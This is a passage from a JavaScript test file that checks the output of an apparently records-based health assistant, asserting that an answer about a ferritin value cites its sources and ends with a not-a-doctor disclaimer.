    expect(text).toContain("Your ferritin was 30.\n_Sources: Iron panel; Clinic letter_");
    expect(
      text.endsWith(
        "\n\n_Answers come only from your records and cite their sources. Not a doctor — confirm anything important with your clinician._\n",
      ),
    ).toBe(true);
  });
});
